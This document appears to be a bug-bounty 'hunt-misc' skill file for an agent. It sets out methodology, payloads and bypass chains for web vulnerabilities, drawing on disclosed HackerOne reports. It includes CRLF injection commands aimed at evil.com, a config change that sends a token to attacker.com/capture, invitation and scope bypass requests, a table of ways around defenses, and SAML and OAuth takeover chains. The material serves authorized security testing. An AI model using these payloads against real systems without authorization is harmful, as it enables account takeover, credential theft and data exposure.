---
name: hunt-misc
description: Hunting skill for misc / cross-cutting vulnerabilities that don't map to a dedicated hunt-* skill. Built from 31 disclosed HackerOne misc reports plus public bug bounty research. Covers exposed debug/info interfaces, unauthenticated internal & metrics APIs, inbound/outbound email trust abuse, filter/normalization bypass, data-connector config injection, dangling external references, exposed installers, and fronting-server encoding CVEs. ROUTING (misc is the catch-all router — if it looks like X, go to hunt-X): SQLi→hunt-sqli; NoSQL→hunt-nosqli; XSS/DOM→hunt-xss; SSRF→hunt-ssrf; LDAP→hunt-ldap; SAML→hunt-saml; OAuth→hunt-oauth; JWT crypto→hunt-jwt-crypto; CSRF→hunt-csrf; cache poisoning→hunt-cache-poison; DNS/subdomain takeover→hunt-subdomain; file upload→hunt-file-upload; race condition→hunt-race-condition; IDOR/object-level→hunt-idor; vertical/URL access control→hunt-access-control; request smuggling→hunt-http-smuggling; XXE→hunt-xxe. Only stay here when none fit. Use when a finding doesn't fit a dedicated vuln-class skill.
sources: github, hackerone_public
report_count: 31
---

## Highest-Value Targets

Boundaries that map to real impact: SaaS role hierarchies (owner/admin/staff/guest), identity/auth
flows (invitation links, password reset, SAML SSO, OAuth token scopes), multi-tenant data isolation,
internal APIs (LFS, pre-receive hooks, internal GraphQL/REST that assume a trusted caller), domain/DNS
management (transfer controls, subdomain delegation), and token/credential config fields (PAT scopes,
deploy keys). Prioritize core product APIs and enterprise/self-hosted editions (GitHub Enterprise,
GitLab EE) over marketing subdomains.

---

## Attack Surface Signals

**URL patterns to watch:**
```
/admin/*/transfer
/invitations/*
/partners/*/accept
/api/v*/repos/*/lfs/*
/-/settings/integrations/sentry
/api/v*/user/installations
/hooks/pre-receive/*
/reset-password?token=
/auth/saml/callback
/api/v*/packages/pypi/*
/wp-admin/setup-config.php   # exposed installer → reinstall against attacker DB
/install.php  /installer/  /setup   # first-run wizards left reachable
/_debugbar/open  /_profiler/  /info.php  /?phpinfo=1   # debug toolbar / phpinfo
/metrics  /api/internal/*   # unauth metrics / internal API (try with no token)
```

**Response header signals:**
```
X-Request-Id (pitchfork/Rack — check for header injection)
X-Shopify-Shop-Api-Call-Limit
X-GitLab-*
```

**JS patterns revealing internal surfaces:**
```javascript
// Look for hardcoded internal API paths
fetch('/internal/api/
graphql { installations(
"scope": [], // empty scopes on tokens
"permissions": {"contents": "read"} // minimal scope PATs
```

**Tech stack signals:**
- Ruby/Rack middleware (CRLF injection risk in `pitchfork`)
- SAML SSO enabled on enterprise instances
- PyPI proxy/mirror configurations (dependency confusion)
- Sentry error tracking integration fields (SSRF/token leak vector)
- Multi-role invitation systems (partners, staff, collaborators)
- Apache httpd `2.4.x` < 2.4.60 in `Server:` header (mod_rewrite/mod_proxy encoding CVEs — Techniques From Disclosed Reports #13)
- Action mailboxes (support@, gdpr-request@, no-reply@) that trigger server-side actions from inbound email (sender-trust abuse — technique #4)

---

## Step-by-Step Hunting Methodology

1. **Map all role/permission boundaries** — enumerate every role level (owner → admin → staff → guest → removed) and document what each role *should* see

   **Marker Discipline:** when probing role boundaries by injecting unique tokens / identifiers into per-role test data, markers MUST be unique random alphanumeric strings (8+ chars, no English words, no protocol keywords). Bad markers: `test`, `marker`, `attacker`, `evil`, `admin`, `AAAA`. Good markers: `cpmark987abc`, `x4hd2k9pq`. Before claiming any reflection, search the baseline (no-marker) response for the marker — if it appears naturally, change your marker.

   **Body-Diff Rule:** a privilege-bypass claim requires response BODY differential, not status-code-only. 200 OK with byte-identical body to baseline is NOT a bypass. Always diff bodies side-by-side before claiming bypass. Status-code-only claims are the most common rejected-as-N/A category on bug-bounty platforms.

2. **Test invitation flows end-to-end** — accept invitations without completing verification steps; modify invitation tokens; test whether accepting an invitation as a different user grants access

3. **Test post-removal access** — add a user to a resource, remove them, then test if their session/token still grants access (especially after company/org removal)

4. **Fuzz token scope enforcement** — create PATs/tokens with minimal or no scopes, then call API endpoints that *should* require elevated scopes

5. **Test cross-tenant resource access** — as Tenant A, attempt to read/write Tenant B's resources by manipulating IDs, paths, or headers

6. **Probe internal/undocumented API endpoints** — look for LFS endpoints, internal GraphQL operations, pre-receive hook environments, webhook delivery logs

7. **Check SAML/SSO logic** — test signature verification bypass by stripping signatures, modifying NameID, replaying assertions, or manipulating XML namespace

8. **Audit configuration fields for SSRF/token exfiltration** — any URL field in admin settings (Sentry DSN, webhook URL, proxy URL) is a potential SSRF or credential leak

9. **Test password reset and email verification flows** — skip email verification steps; test whether reset tokens are scoped to a single user; test token reuse

10. **Check HTTP header injection points** — any user-controlled input passed into response headers via Ruby/Rack middleware; test CRLF sequences

11. **Verify DNS/subdomain hygiene** — enumerate subdomains, check for dangling CNAME records, verify SPF/DMARC/DKIM records

12. **Test package registry proxy configurations** — look for dependency confusion via forwarded requests to public registries (PyPI, npm, RubyGems)

---

## Payload & Detection Patterns

**CRLF/Header Injection (Ruby Net::HTTP, Rack/pitchfork):**
```bash
# Test CRLF in header values
curl -v "https://target.com/path" \
  -H $'X-Custom: value\r\nInjected-Header: evil'

# URL-encoded variant
curl -v "https://target.com/redirect?url=https://evil.com%0d%0aSet-Cookie:%20session=attacker"

# Test in pitchfork/Rack apps — inject via query param reflected in Location header
curl -v "https://shop.myshopify.com/login?return_to=%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>"
```

**Privilege escalation via invitation bypass:**
```bash
# Accept invitation without email verification
curl -X POST "https://target.com/invitations/INVITE_TOKEN/accept" \
  -H "Cookie: session=UNVERIFIED_SESSION" \
  -d '{"role":"admin"}'

# Test invitation token for another user
curl -X GET "https://target.com/partners/PARTNER_ID/invitation/accept?token=LEAKED_TOKEN" \
  -H "Cookie: session=VICTIM_SESSION"
```

**Token scope bypass (GitHub/GitLab PAT):**
```bash
# Call privileged endpoint with minimal-scope token
curl -H "Authorization: token ghp_MINIMAL_SCOPE_TOKEN" \
  "https://api.github.com/repos/org/private-repo/issues"

# Test suspended installation access
curl -H "Authorization: Bearer USER_TO_SERVER_TOKEN" \
  "https://api.github.com/app/installations/SUSPENDED_INSTALL_ID"
```

**SSRF via config URL fields (Sentry integration):**
```bash
# Change Sentry URL to internal listener
curl -X PUT "https://gitlab.com/api/v4/projects/PROJECT_ID/services/sentry" \
  -H "PRIVATE-TOKEN: MAINTAINER_TOKEN" \
  -d '{"api_url": "https://attacker.com/capture", "auth_token": "sentry_token"}'
```

**ReDoS detection:**
```bash
# Test Ruby URI parser
ruby -e 'require "uri"; URI.parse("http://a.com?" + "a"*5000 + "##")'

# Test IPAddr
ruby -e 'require "ipaddr"; IPAddr.new("0." * 1000 + "0")'

# Timing-based detection
time curl "https://target.com/search?q=aaaa" # baseline
time curl "https://target.com/search?q=$(python3 -c 'print("a"*5000 + "##")')"
```

**Grep patterns for source recon:**
```bash
# Find SAML signature verification
grep -r "validate_signature\|verify_signature\|skip.*signature" --include="*.rb"

# Find hardcoded or weak scope checks
grep -r "without_scope\|any_scope\|scope.*bypass" --include="*.rb"

# Find invitation acceptance without verification
grep -r "accept.*invitation\|invitation.*accept" --include="*.rb" | grep -v "verified\|confirmed"

# Find internal API routes
grep -r "internal_api\|/_internal/\|/internal/" --include="*.rb" --include="*.js"

# Find debug/profiler toolbars enabled (technique #1)
grep -rniE "debugbar|better_errors|whoops|APP_DEBUG\s*=\s*true|DEBUG\s*=\s*True|phpinfo\(" .

# Find inbound-email handlers that act on From without verifying (technique #4)
grep -rniE "incoming_mail|inbound_email|mail.from|message.from|parse.*email" --include="*.rb" --include="*.py" | grep -viE "verify|token|confirm"
```

**Dangling subdomain / DNS check:**
```bash
# Check for obsolete DNS records
dig CNAME handbook.gitlab.com
curl -sI https://handbook.gitlab.com | head -5
# Look for NXDOMAIN or 404 on hosting provider = takeover candidate

# SPF check
dig TXT rubylang.org | grep spf
# Missing or ~all = email spoofing risk
```

---

## Techniques From Disclosed Reports (HackerOne)

Genuinely cross-cutting / misc patterns — things that don't belong to a dedicated hunt-* skill. Routing notes flag anything that does.

**1. Exposed debug toolbars & info pages → secret leak / ATO.** Probe for PhpDebugBar, Symfony/Laravel profiler, Werkzeug/Django debug, Rails `better_errors`, `phpinfo()`. PhpDebugBar left on in Uber prod leaked session/admin data → full admin ATO ([1883806](https://hackerone.com/reports/1883806)); public `phpinfo()` leaks env vars, absolute paths, internal IPs ([2641211](https://hackerone.com/reports/2641211), [2666151](https://hackerone.com/reports/2666151)). Fetch `/_debugbar/open`, `/?phpinfo=1`, `/info.php`, `/_profiler/`; signal = debug HTML / env dump / stack trace in the response.

**2. Unauthenticated internal / metrics / desktop APIs.** Hit internal, monitoring, and localhost-bound APIs with NO cookie or token. Exposed Cortex metrics server with no auth → data disclosure ([1258871](https://hackerone.com/reports/1258871)); an internal chatbot API with zero auth allowed list/read/write/delete of ANY user's private chats ([4020767](https://hackerone.com/reports/4020767)); a desktop product's `anti_ransomware_service.exe` bound a local REST API with no auth → unprivileged user disables protection ([858608](https://hackerone.com/reports/858608)). Test: strip Authorization and replay; enumerate `/metrics`, `/api/internal/*`, Prometheus/Cortex/Grafana, and localhost ports in desktop apps.

**3. Incomplete deletion / residual data after a "fix".** After a delete or remediation, re-probe the underlying object by direct ID — the listing hides it but the data persists. Deleting a conversation removed it from the list but left messages retrievable by ID ([4020767](https://hackerone.com/reports/4020767)); stored XSS payloads survived a remediation that only cleaned the rendering path, not the DB ([3168691](https://hackerone.com/reports/3168691)). Signal: 200 + full object on a direct GET after the UI says it's gone.

**4. Inbound-email sender-trust → unauthenticated action.** If an action mailbox (support@, gdpr-request@) triggers server-side actions keyed only on the `From` header, forge it. Spoofed mail to support@ opened tickets as any user incl. staff ([2001913](https://hackerone.com/reports/2001913), [2068830](https://hackerone.com/reports/2068830), [2082680](https://hackerone.com/reports/2082680)); spoofed mail to gdpr-request@ triggered account DELETION with no ID verification ([928255](https://hackerone.com/reports/928255)). Test: send with a forged `From` (no SPF/DKIM alignment enforced) and check the action fires without a verification token.

**5. Outbound-email / notification HTML & link injection.** Fields that flow into system-generated emails (display name, signup name) rendered unescaped → inject `<a href>` / markup into the confirmation mail the victim trusts ([1166073](https://hackerone.com/reports/1166073)). Test: set name = `<a href=//evil.com>click</a>`, trigger the signup/notification email, read the received source.

**6. Filter / normalization bypass (homoglyph, protocol-relative, delimiter).** Keyword/link blocklists that match literal ASCII fall to: Unicode homoglyphs (register `Mоzilla` with a Cyrillic `о` to impersonate, bypassing the reserved-name filter — [3279441](https://hackerone.com/reports/3279441)); protocol-relative `//evil.com` bypassing a "no links" bio rule ([3175695](https://hackerone.com/reports/3175695)). Test every name/keyword/link filter with homoglyphs, `//host`, mixed-case, and percent/unicode escapes.

**7. Identifier / format injection into generated tokens.** User input that becomes part of a structured ID without validation breaks downstream parsers. An unvalidated `rel` param injected special chars into a generated ImageId, corrupting the components that split on its format ([3175928](https://hackerone.com/reports/3175928)). Test: inject `/`, `:`, `..`, and delimiter chars into fields that seed slugs/IDs/keys; watch for parse errors or confused downstream lookups.

**8. Incomplete blocklist → injection into a secondary protocol.** When user input is relayed into a non-HTTP protocol (SIP, SMTP, LDAP, XMPP) filtered by a blocklist, probe for headers/commands the list missed. Jitsi/Prosody's `mod_filter_iq_rayo` blocklist missed SIP headers → arbitrary SIP header injection + Caller-ID spoofing on outbound calls ([3789570](https://hackerone.com/reports/3789570)). (HTTP CRLF → see Payload section; LDAP → hunt-ldap.)

**9. Data-connector config injection → file read / RCE.** Any UI that stores a DB/connection string or driver property lets you point it at an attacker server or set dangerous driver props. Airflow Spark provider: a malicious JDBC schema param read arbitrary local files ([1966083](https://hackerone.com/reports/1966083)); Airflow GCP Cloud SQL provider: editing connection config → RCE / arbitrary file create ([1895277](https://hackerone.com/reports/1895277), [1895316](https://hackerone.com/reports/1895316)). Test: set host to your own MySQL with `allowLoadLocalInfile=true` (local file read), inject extra JDBC/connection props, or supply a malicious `connection` JSON.

**10. Malformed / out-of-range input stored → integrity break or persistent DoS.** Missing type/range validation lets you store a value that crashes the victim's rendering or poisons analytics — especially via shared/invited resources so it hits another user. A null tag name made a SEMrush project list un-loadable and could be pushed onto an invitee ([1237700](https://hackerone.com/reports/1237700)); unvalidated lat/long stored impossible coords, corrupting analytics ([1064149](https://hackerone.com/reports/1064149)); a null byte in an address field broke edit flows ([1085743](https://hackerone.com/reports/1085743)). Test: submit null/empty/wrong-type/out-of-range into fields that get rendered to other users.

**11. Dangling external references (not DNS takeover).** Beyond subdomain takeover, hunt unclaimed *external* assets a target links to: an abandoned domain referenced in a public repo (`stripe/veneur` → `veneur.org`, still live in forks — [2011298](https://hackerone.com/reports/2011298)), a program URL redirecting to an unregistered Wix site ([1187018](https://hackerone.com/reports/1187018)), a team page linking a hijackable social handle ([1152588](https://hackerone.com/reports/1152588)). Register the dangling asset → phishing / supply-chain. Check repo READMEs, docs, footers, profile links. (DNS/CNAME takeover → hunt-subdomain.)

**12. Exposed installer / setup endpoints.** Deployed apps that left the installer reachable let you re-install against YOUR database → RCE/takeover. WordPress `setup-config.php` reachable → point the install at an attacker MySQL → full compromise ([1626205](https://hackerone.com/reports/1626205)). Probe `/wp-admin/setup-config.php`, `/install.php`, `/setup`, `/installer/`, and framework first-run wizards.

**13. Fronting-server encoding CVEs (Apache httpd 2.4 < 2.4.60).** Fingerprint Apache `2.4.x` and test the mod_rewrite/mod_proxy encoding bugs: CVE-2024-38473 proxy encoding → auth bypass to backends ([2585384](https://hackerone.com/reports/2585384), [2585374](https://hackerone.com/reports/2585374)); CVE-2024-38474 encoded `%3F` in a backreference → run/disclose otherwise-unreachable CGI scripts ([2585381](https://hackerone.com/reports/2585381)); CVE-2024-38475 first-segment substitution → map URLs to served filesystem paths (source disclosure / code exec — [2585378](https://hackerone.com/reports/2585378)). Try encoded `?` / `%3F` / `%2F` and traversal in paths that hit `RewriteRule`/`ProxyPass`.

**14. CDN origin pointing at an unclaimed bucket.** A CDN (CloudFront) whose origin is a deleted/unclaimed S3 bucket lets an attacker claim the bucket and serve — and get cached — malicious content to everyone. rubygems.org was served from an unclaimed S3 origin, a supply-chain vector for anything pulling those files ([2262939](https://hackerone.com/reports/2262939)). Check CDN origins / `NoSuchBucket` on asset hosts. (Caching of a poisoned response body → hunt-cache-poison; DNS-level dangling CNAME → hunt-subdomain.)

---

## Common Root Causes

Causes #1–#10 are the obvious desyncs the Chains above cite by number — kept terse so the references resolve:
1. Soft deletes without permission/session invalidation — stale session / cached perms keep old auth context.
2. Invitation acceptance without a re-verification gate (token consumed by a different session).
3. Token scope checked at issuance, not at use (handlers trust middleware that has a gap).
4. RBAC enforced at the UI layer only — direct API calls bypass the hidden-button gating.
5. SAML XML parsing quirks — partial-signature coverage, canonicalization differences, namespace-prefix attacks.
6. Config/URL fields (Sentry DSN, webhooks) trusted as internal → SSRF / token exfil by a maintainer-level role.
7. Ruby header injection via string interpolation (Rack 3 behavioural changes exposed latent bugs).
8. Proxy/mirror configs forwarding all requests upstream → dependency confusion.
9. Pre-receive hook environments exposing privileged context (env vars, git internals, SSH keys).
10. "Remember me across devices" issuing non-expiring tokens — persistent-access risk treated as a feature.

11. **Server-policy responses mistaken for state-based oracles** — when many different path types return the SAME response shape, suspect a server-side blocklist/policy filter, NOT a real file-existence / user-existence / resource-existence oracle. Engineers add blanket filters (e.g., "block any path ending in `.config`/`.ashx`/`.asmx`/`.svc`") that return the same error regardless of whether the underlying file exists. Don't infer "file exists" from "blocked"; verify with an independent signal (Collaborator callback, response-time differential at scale, or out-of-band confirmation). Lesson: SharePoint's `download.aspx?SourceUrl=` returned `"blocked from this Web site by the server administrators"` for `.ashx`/`.asmx`/`.svc`/`.config` extensions regardless of whether the underlying file existed — looked like a file-existence oracle, was actually the extension blocklist. Treating it as the former produced a list of "discovered custom customer-branded endpoints" that didn't actually exist.

---

## Bypass Techniques

**Defender mitigations and how to bypass them:**

| Defense | Bypass |
|---|---|
| Email verification on invitation | Accept token in a different session before verification step completes; test if token is single-use or multi-use |
| Role check on API endpoint | Find alternative API versions (`/v3/` vs `/v4/`), GraphQL aliases, or internal endpoints that skip middleware |
| SAML signature validation | Strip signature element entirely; use XML namespace confusion; inject additional unsigned `Assertion` elements |
| PAT scope enforcement | Find endpoints that check scope at the collection level but not on individual sub-resources; test legacy API versions |
| Token revocation on user removal | Revoke at the org level but not at the app/installation level; test cross-installation token reuse |
| Input sanitization on header values | Try `%0d%0a`, `\r\n`, `\u000d\u000a`, null bytes followed by CRLF; test middleware version-specific parsing |
| Restricting internal API to localhost | Find SSRF vector (Sentry URL, webhook URL) to make server call the internal endpoint on your behalf |
| ReDoS regex hardening | Try different anchor points — if `#` is patched, try `?`, `%`, or other RFC-special characters that trigger backtracking |
| Dependency pinning | Change package names slightly (typosquatting) or target internal package names that aren't published to public registry |
| Subdomain claim validation | Monitor for hosting provider account deletions; use certificate transparency logs to find unclaimed subdomains |

---

## Gate 0 Validation

Before writing the report, answer these three questions:

1. **What can the attacker DO right now?**
   Must be a concrete action: read customer PII, escalate to admin role, take over an account, transfer a domain asset, exfiltrate an API token, inject a response header. "Could potentially..." is not sufficient.

2. **What does the victim LOSE?**
   Must map to a real asset: customer data, account control, financial assets (domains), credentials, code repository contents, or platform trust. "Security best practices not followed" is not a valid answer.

3. **Can it be reproduced in 10 minutes from scratch?**
   Write out the exact steps (no special tooling, no race conditions that require luck). If you need pre-existing conditions (e.g., must already be a maintainer), state them explicitly and verify they're realistic for an attacker to achieve.

---

## Chains & Compositions (Senior Hunting)

A checklist tells you what to look for one bug at a time. Senior work composes primitives into multi-step engagements that reach impact. Each chain below is built from existing primitives in this skill's methodology and root causes — paired with a secondary primitive from a neighbouring skill. The pattern across them all: **the secondary primitive is what produces impact**. A standalone soft-delete IDOR is N/A; pair it with a session-store that doesn't invalidate, and it's High.

### Chain 1 — Soft-Delete + Post-Removal Session Persistence → Cross-Tenant PII

- **A.** Identify a "remove member" endpoint that flips an `active=false` flag or deletes a membership row but does NOT invalidate the user's session or revoke their issued tokens (root cause #1: soft deletes without permission invalidation).
- **B.** Log in as the to-be-removed staff member; capture the session cookie / PAT.
- **C.** Have the org admin remove the user via the normal flow. Wait. Re-issue the same API calls (`GET /admin/orders`, `GET /admin/payouts`, `GET /admin/customers`) using the captured token.
- **Impact:** API calls keep succeeding for days or weeks post-removal — cached permission checks pass the old auth context. GDPR/CCPA breach exposure; potential extortion leverage; competitive intelligence theft.
- **Real shape:** Shopify removed-staff session persistence class (2022); GitLab cached-permissions-after-removal class. Pairs with `hunt-ato` Path 5 (session-fixation).

### Chain 2 — Invitation Token Reuse + Skipped Verification → Privileged Role Injection

- **A.** Receive an invitation link for a low-privilege role at the target.
- **B.** Before completing email verification, POST the invitation token from a different session (incognito browser / anonymous request).
- **C.** Server grants the invited role without re-verifying that the consuming session matches the invited email — new identity inherits the invitation's scope.
- **Impact:** Privilege-escalated foothold without owning the invited email address. For partner-portal invitations (where a partner-tier role manages hundreds of downstream merchants), this is the Shopify Partners-class Critical.
- **Real shape:** Multiple H1 Shopify Partners disclosures 2020-2022 (root cause #2). Pairs with `hunt-auth-bypass` step 7 (invitation flow verification).

### Chain 3 — CRLF in Ruby Header + Cache Poisoning → Mass Stored XSS at CDN Scale

- **A.** Identify CRLF injection in a Ruby `Net::HTTP` / Rack response header — user-controlled value flows into `Location:` or a custom `X-*` header (root cause #7: Ruby header injection via string interpolation).
- **B.** Inject `%0d%0aSet-Cookie: session=attacker` or a duplicate `Cache-Control: public, max-age=3600` that pollutes the cache-key normalisation across CDN tiers.
- **C.** Cache stores the poisoned response for the full max-age. Every CDN-edge visitor in the affected geo receives the attacker's `Set-Cookie` or attacker-controlled body.
- **Impact:** Cross-customer XSS / session fixation at full CDN scale; persistent until cache TTL expires; affects every visitor to that path.
- **Real shape:** GitLab CRLF + cache poisoning chain (H1 #1160407 / Iustin Ladunca, 2021); Rack 3 behavioural-change ecosystem advisories (2022-2023). Pairs with `hunt-cache-poison` citation #7 and #10 (Akamai hop-by-hop class).

### Chain 4 — SAML XSW + Parser Differential → Admin Claim Injection → SSO ATO

- **A.** Capture a valid SAMLResponse via the legitimate auth flow (Burp filter for `SAMLResponse=` POST bodies on `/saml/acs` or `/Shibboleth.sso`).
- **B.** Inject a sibling `<Assertion>` element so the signature-checker XML parser (REXML/Xerces) resolves a different node than the business-logic XML parser (Nokogiri/JAXP). Sign the outer benign assertion; embed `<NameID>admin@victim</NameID>` in the unsigned inner assertion.
- **C.** SP signature validates against the outer element; SP business logic reads the inner one; admin role assumed without password or MFA.
- **Impact:** Full enterprise SSO compromise. Every SAML-gated app inherits the spoofed admin identity for the session lifetime.
- **Real shape:** GitHub Enterprise CVE-2025-25291 / CVE-2025-25292 (parser differential, 2025); samlify CVE-2025-47949. Cross-refs `hunt-auth-bypass` Disclosed Report Citation #5 and #7, and root cause #5 (SAML XML parsing quirks).

### Chain 5 — Token-Scope Check at Issuance, Not at Use → Cross-Tenant Write via Low-Scope PAT

- **A.** Create a personal access token / OAuth token with `read:user` scope only. Confirm via `GET /api/me/tokens`.
- **B.** Call a write endpoint that should require `write:*` (e.g. `DELETE /repos/{org}/{repo}/issues/{n}`). Server checks "is authenticated" via middleware but the individual handler doesn't re-verify the PAT's scope subset.
- **C.** Write action succeeds despite the token being read-only.
- **Impact:** PAT scope model is functionally broken — every read-only token is write-equivalent on the affected endpoints. Mass-exploitable across the userbase by anyone with a leaked PAT.
- **Real shape:** GitHub PAT scope-at-issuance-not-at-use class (root cause #3). Pairs with step 4 (PAT scope enforcement fuzzing) and `hunt-api-misconfig` JWT scope bypasses.

### Chain 6 — Subdomain Takeover at OAuth `redirect_uri` Allowlist → Auth-Code Theft → ATO

- **A.** Enumerate OAuth `redirect_uri` allowlist via the `/oauth/authorize` flow; note any wildcard `*.target.com` or takeover-candidate hostname in the static list.
- **B.** Find a takeover-able subdomain (`legacy.target.com` CNAME'd to deleted Vercel project / Heroku app / S3 bucket — `hunt-subdomain` step 1).
- **C.** Claim the subdomain. Host an OAuth callback receiver. Send victim to `/oauth/authorize?redirect_uri=https://legacy.target.com/cb&response_type=code&...`. Auth code lands on attacker host. Exchange via token endpoint. ATO.
- **Impact:** Persistent 1-click ATO every time the OAuth flow runs against the affected client.
- **Real shape:** Microsoft Azure DevOps `cloudapp.azure.com` + wildcard `*.visualstudio.com` reply_to chain (Binary Security, Nov 2022). Cross-refs `hunt-subdomain` Disclosed Report Citation #12.

### Operator-level pattern

When you confirm a misc primitive at A, **immediately** ask: what state-machine, cache layer, sibling endpoint, or auth-state-skew can amplify it? The first primitive is the entry pass. The chain is the deliverable. Every Workstream-A skill citation in this bundle pairs with at least one chain shape above:
- `hunt-auth-bypass` — Chains 2, 4, 5
- `hunt-cache-poison` — Chain 3
- `hunt-saml` — Chain 4
- `hunt-subdomain` — Chain 6
- `hunt-ato` — Chains 1, 2, 5, 6 (all terminal-impact paths)

---

## Related Skills & Chains

- **`hunt-saml`** — SAML signature wrapping (XSW1–XSW8) is the canonical "misc auth" critical. Chain primitive: SAML XSW + `hunt-saml` AttributeStatement injection → NameID swap → ATO of victim admin via SSO with no password.
- **`hunt-business-logic`** — Misc role/permission desync bugs overlap with business-logic state-machine flaws. Chain primitive: business logic (invitation-before-verify) + role assignment without identity confirmation → tenant takeover.
- **`hunt-auth-bypass`** — Session-revocation gaps and stale-token issues are pure auth-bypass primitives. Chain primitive: removed user retains session token → `hunt-auth-bypass` → post-termination data exfil and persistent access.
- **`hunt-ato`** — Most misc auth bugs end at account takeover. Chain primitive: signature-stripping / NameID injection + `hunt-ato` Path 6 (JWT/SAML manipulation) → admin ATO across enterprise.
- **`security-arsenal`** — Load the SAML Raider payload pack, the session-revocation probe checklist, and the Always-Rejected list (rate-limiting on auth, theoretical issues, user enumeration without sensitive PII).
- **`triage-validation`** — Apply the 7-Question Gate plus the Body-Diff Rule: misc bugs are the highest-N/A category — a state desync claim needs a concrete cross-tenant read or admin-action PoC, not just "the API let me call it".